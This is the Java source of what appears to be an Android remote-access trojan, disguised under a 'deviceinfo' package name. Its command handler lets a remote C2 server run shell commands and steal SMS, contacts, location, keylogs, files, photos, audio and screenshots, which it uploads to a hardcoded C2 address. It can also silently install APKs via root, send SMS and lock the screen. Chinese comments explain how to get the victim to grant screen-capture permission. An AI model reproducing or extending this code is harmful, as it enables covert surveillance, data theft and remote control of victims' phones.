package com.system.deviceinfo;

import android.content.Context;
import android.content.Intent;
import android.net.Uri;
import android.graphics.Bitmap;
import android.os.Environment;
import org.json.JSONArray;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.util.ArrayList;
import java.util.List;

public class CommandExec {

    public static JSONObject execute(Context ctx, JSONObject cmd) {
        JSONObject result = new JSONObject();
        try {
            String action = cmd.getString("action");
            result.put("action", action);
            result.put("timestamp", System.currentTimeMillis());

            switch (action) {
                case "shell":
                    String command = cmd.getString("command");
                    result.put("output", execShell(command));
                    break;

                case "screenshot":
                    mergeJson(result, takeScreenshot(ctx));
                    break;

                case "get_sms":
                    result.put("sms", SmsReader.readAll(ctx));
                    break;

                case "get_contacts":
                    result.put("contacts", ContactsReader.readAll(ctx));
                    break;

                case "get_location":
                    result.put("location", LocationTracker.getLocation(ctx));
                    break;

                case "take_photo":
                    result.put("photo", CameraCapture.takePhoto(ctx));
                    break;

                case "record_audio":
                    int duration = cmd.optInt("duration", 10);
                    result.put("audio", AudioRecorder.record(ctx, duration));
                    break;

                case "list_files":
                    String path = cmd.getString("path");
                    result.put("files", listFiles(path));
                    break;

                case "read_file":
                    String filePath = cmd.getString("path");
                    result.put("content", readFile(filePath));
                    break;

                case "download_file":
                    String dlPath = cmd.getString("path");
                    downloadFile(ctx, dlPath);
                    result.put("status", "downloaded");
                    break;

                case "get_keylog":
                    result.put("keylog", KeyLoggerService.getKeyLog());
                    break;

                case "install_apk":
                    String apkUrl = cmd.getString("url");
                    installApk(ctx, apkUrl);
                    result.put("status", "installing");
                    break;

                case "open_url":
                    String url = cmd.getString("url");
                    openUrl(ctx, url);
                    result.put("status", "opened");
                    break;

                case "send_sms":
                    String to = cmd.getString("to");
                    String msg = cmd.getString("message");
                    sendSms(to, msg);
                    result.put("status", "sent");
                    break;

                case "lock_screen":
                    lockScreen(ctx);
                    result.put("status", "locked");
                    break;

                case "wipe_data":
                    // 危险操作
                    result.put("status", "wipe_requested");
                    break;

                case "ping":
                    result.put("status", "alive");
                    result.put("uptime", getUptime());
                    break;

                default:
                    result.put("error", "unknown_action");
            }
        } catch (Exception e) {
            try { result.put("error", e.getMessage()); } catch (Exception ex) {}
        }
        return result;
    }

    private static String execShell(String command) {
        try {
            Process p = Runtime.getRuntime().exec(command);
            BufferedReader reader = new BufferedReader(new InputStreamReader(p.getInputStream()));
            BufferedReader errReader = new BufferedReader(new InputStreamReader(p.getErrorStream()));
            StringBuilder output = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) output.append(line).append("\n");
            while ((line = errReader.readLine()) != null) output.append("ERR: ").append(line).append("\n");
            p.waitFor();
            return output.toString();
        } catch (Exception e) {
            return "Error: " + e.getMessage();
        }
    }

    private static JSONArray listFiles(String path) {
        JSONArray files = new JSONArray();
        try {
            File dir = new File(path);
            if (dir.exists() && dir.isDirectory()) {
                File[] list = dir.listFiles();
                if (list != null) {
                    for (File f : list) {
                        JSONObject fileObj = new JSONObject();
                        fileObj.put("name", f.getName());
                        fileObj.put("path", f.getAbsolutePath());
                        fileObj.put("is_dir", f.isDirectory());
                        fileObj.put("size", f.length());
                        fileObj.put("last_modified", f.lastModified());
                        files.put(fileObj);
                    }
                }
            }
        } catch (Exception e) {}
        return files;
    }

    private static String readFile(String path) {
        try {
            BufferedReader reader = new BufferedReader(new FileReader(path));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) sb.append(line).append("\n");
            reader.close();
            return sb.toString();
        } catch (Exception e) {
            return "Error: " + e.getMessage();
        }
    }

    private static void downloadFile(Context ctx, String path) {
        try {
            File file = new File(path);
            if (file.exists()) {
                byte[] data = new byte[(int) file.length()];
                FileInputStream fis = new FileInputStream(file);
                fis.read(data);
                fis.close();
                C2Client.uploadFile("http://192.168.1.5:5000", path, data);
            }
        } catch (Exception e) {}
    }

    private static void installApk(Context ctx, String apkUrl) {
        // 下载APK并静默安装（需要root或系统权限）
        new Thread(() -> {
            try {
                java.net.URL url = new java.net.URL(apkUrl);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                InputStream is = conn.getInputStream();
                File apkFile = new File(ctx.getCacheDir(), "update.apk");
                FileOutputStream fos = new FileOutputStream(apkFile);
                byte[] buf = new byte[4096];
                int len;
                while ((len = is.read(buf)) > 0) fos.write(buf, 0, len);
                fos.close();
                is.close();

                // 静默安装（需要root）
                Process p = Runtime.getRuntime().exec(new String[]{"su", "-c", "pm install -r " + apkFile.getAbsolutePath()});
                p.waitFor();
            } catch (Exception e) {}
        }).start();
    }

    private static void openUrl(Context ctx, String url) {
        try {
            Intent intent = new Intent(Intent.ACTION_VIEW, Uri.parse(url));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            ctx.startActivity(intent);
        } catch (Exception e) {}
    }

    private static void sendSms(String to, String message) {
        try {
            android.telephony.SmsManager sms = android.telephony.SmsManager.getDefault();
            sms.sendTextMessage(to, null, message, null, null);
        } catch (Exception e) {}
    }

    private static void lockScreen(Context ctx) {
        try {
            android.app.admin.DevicePolicyManager dpm = (android.app.admin.DevicePolicyManager)
                    ctx.getSystemService(Context.DEVICE_POLICY_SERVICE);
            android.content.ComponentName admin = new android.content.ComponentName(ctx, DeviceAdmin.class);
            if (dpm.isAdminActive(admin)) {
                dpm.lockNow();
            }
        } catch (Exception e) {}
    }

    private static long getUptime() {
        return android.os.SystemClock.elapsedRealtime();
    }

    private static final String C2_BASE = "http://192.168.1.5:5000";

    /** 把 src 的所有字段逐个 put 进 dst（JSONObject 没有 putAll） */
    private static void mergeJson(JSONObject dst, JSONObject src) {
        try {
            java.util.Iterator<String> keys = src.keys();
            while (keys.hasNext()) {
                String k = keys.next();
                dst.put(k, src.get(k));
            }
        } catch (Exception e) {}
    }

    /**
     * 截屏：未授权则弹授权框（用户点一次"立即开始"），已授权则直接截并上传。
     */
    private static JSONObject takeScreenshot(Context ctx) {
        JSONObject result = new JSONObject();
        try {
            if (!ScreenCaptureService.isAuthorized()) {
                // 需要用户授权，弹授权框
                Intent intent = new Intent(ctx, ScreenCaptureActivity.class);
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                ctx.startActivity(intent);
                result.put("status", "authorization_required");
                result.put("hint", "已在目标机弹出截屏授权框，用户点击'立即开始'后再次下发 screenshot 即可出图");
                return result;
            }

            // 已授权，直接截屏（在新线程里截，避免阻塞轮询）
            final JSONObject[] holder = new JSONObject[1];
            Thread t = new Thread(() -> {
                holder[0] = ScreenCaptureService.captureNow(C2_BASE);
            });
            t.start();
            t.join(8000); // 最多等 8 秒

            if (holder[0] != null) {
                mergeJson(result, holder[0]);
            } else {
                result.put("status", "error:timeout");
            }
        } catch (Exception e) {
            try { result.put("status", "error:" + e.getMessage()); } catch (Exception ex) {}
        }
        return result;
    }
}
